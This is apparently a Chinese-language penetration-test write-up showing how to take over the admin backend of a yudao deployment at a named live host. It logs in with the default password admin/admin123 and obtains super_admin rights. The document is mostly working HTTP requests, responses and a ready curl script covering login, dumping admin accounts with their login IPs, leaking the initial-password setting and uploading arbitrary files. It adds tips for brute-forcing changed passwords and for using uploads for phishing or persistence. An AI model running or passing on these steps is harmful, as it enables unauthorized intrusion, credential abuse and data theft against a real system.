# 芋道 yudao 管理后台默认口令 admin/admin123 → super_admin 完整接管

## 前置条件
- 目标开放 yudao 管理后台 API（典型路径前缀 `/admin-api`，Vue 前端对应 API 域名如 `x-apiadmin.maxai.fun` → A 记录即业务 IP `43.164.130.160`）。
- 无需任何账号/Cookie：初始管理员 `admin` 的口令仍是出厂默认 `admin123`。
- yudao 为多租户框架，请求必须带 `tenant-id` 头（本环境默认租户为 `1`）。
- 无验证码、无登录失败锁定（本环境实测连续尝试不受限）。

## 复现步骤与判据

### 1) 默认口令登录，签发 accessToken
```http
POST /admin-api/system/auth/login HTTP/2
Host: x-apiadmin.maxai.fun
Content-Type: application/json
tenant-id: 1

{"username":"admin","password":"admin123"}
```
```
HTTP/2 200
{"code":0,"msg":"","data":{"userId":1,"accessToken":"<REDACTED>","refreshToken":"<REDACTED>","expiresTime":1793732091836}}
```
**判据**：`code=0` 且 `data.accessToken` 非空 → 口令有效，接管第一步成立。
**失败对照**：口令错误时返回 `code` 非 0、msg 形如"账号密码不正确"，且不签发 token。

### 2) 验证权限级别
```http
GET /admin-api/system/auth/get-permission-info HTTP/2
Host: x-apiadmin.maxai.fun
Authorization: Bearer <TOKEN>
tenant-id: 1
```
```
HTTP/2 200
{"code":0,"data":{"user":{"id":1,"nickname":"管理员","username":"admin"},"roles":["super_admin"],"permissions":["system:user:query","infra:file-config:query",...]}}
```
**判据**：`roles` 含 `super_admin`（最高权限角色）→ 完整后台接管。

### 3) 读后台用户列表（证明权限真实生效，非伪造 token）
```http
GET /admin-api/system/user/page?pageNo=1&pageSize=3 HTTP/2
Host: x-apiadmin.maxai.fun
Authorization: Bearer <TOKEN>
tenant-id: 1
```
```
HTTP/2 200
{"code":0,"data":{"total":2,"list":[{"id":249,"username":"admin888","loginIp":"14.211.253.214"},{"id":1,"username":"admin","loginIp":"198.98.59.50"}]}}
```
**判据**：返回真实业务数据（其他管理员账号与登录 IP）。

### 4) 读系统配置（泄露用户初始密码，支撑口令扩散）
```http
GET /admin-api/infra/config/page?pageNo=1&pageSize=5 HTTP/2
Host: x-apiadmin.maxai.fun
Authorization: Bearer <TOKEN>
tenant-id: 1
```
```
HTTP/2 200
{"code":0,"data":{"total":2,"list":[{"key":"system.user.init-password","value":"admin123"},{"key":"system.user.register-enabled","value":"false"}]}}
```
**判据**：`system.user.init-password` 泄露 → 新建/重置账号的初始口令即 `admin123`。

### 5) 任意文件上传，得到公网可读 URL
```http
POST /admin-api/infra/file/upload HTTP/2
Host: x-apiadmin.maxai.fun
Authorization: Bearer <TOKEN>
tenant-id: 1
Content-Type: multipart/form-data; boundary=...

(file=probe.txt, text/plain)
```
```
HTTP/2 200
{"code":0,"msg":"","data":"https://x-apiadmin.maxai.fun/admin-api/infra/file/1/get/20261104/probe.txt"}
```
**判据**：返回可直接公网访问的文件 URL → 可持久化写入内容（落地页/钓鱼/存储型利用入口）。

### 6) 文件存储配置（确认落盘方式与回传域名）
```http
GET /admin-api/infra/file-config/page HTTP/2
Host: x-apiadmin.maxai.fun
Authorization: Bearer <TOKEN>
tenant-id: 1
```
```
HTTP/2 200
{"code":0,"data":{"total":1,"list":[{"name":"本地开发存储","storage":10,"config":{"basePath":"./data/files","domain":"https://x-apiadmin.maxai.fun"}}]}}
```
**判据**：本地存储 `./data/files` + `domain` 回指本站 → 上传文件持久化在目标主机磁盘上。

## 一行式 curl 复现
```bash
HOST=x-apiadmin.maxai.fun   # 或 IP 直连加 --resolve $HOST:443:43.164.130.160
# 登录
TOKEN=$(curl -sk --noproxy '*' -X POST "https://$HOST/admin-api/system/auth/login" \
  -H 'Content-Type: application/json' -H 'tenant-id: 1' \
  -d '{"username":"admin","password":"admin123"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["accessToken"])')
# 验权
curl -sk --noproxy '*' "https://$HOST/admin-api/system/auth/get-permission-info" \
  -H "Authorization: Bearer $TOKEN" -H 'tenant-id: 1'
# 上传
curl -sk --noproxy '*' -X POST "https://$HOST/admin-api/infra/file/upload" \
  -H "Authorization: Bearer $TOKEN" -H 'tenant-id: 1' -F 'file=@probe.txt'
```

## 失败时的常见原因
- **缺 `tenant-id` 头**：yudao 多租户框架必需，缺了会报租户不存在/异常，与口令无关。
- **口令已被修改**：登录返回 code≠0"账号密码不正确" → 换弱口令字典（admin888 与 admin 同批存在时可参考 `system.user.init-password` 配置）。
- **走系统代理**：Host/解析被代理改写导致 4xx/超时，用 `--noproxy '*'` + `--resolve` 直连。
- **file-config 非本地存储**：若该实例配置了 OSS/COS，上传返回的是存储商域名 URL，落盘判断需相应调整。
- **API 前缀不同**：非 `/admin-api` 部署（如 `/app-api` 或自定义网关前缀）时先从前端 JS 里确认真实前缀。

## 影响与后续入口
默认口令即得 super_admin：可读改全部业务数据与用户、读系统配置（含初始密码）、改文件存储配置，且具备任意文件上传（本地落盘 `./data/files`、公网可读）。后续可结合文件上传做持久化/进一步利用，属于完整后台接管。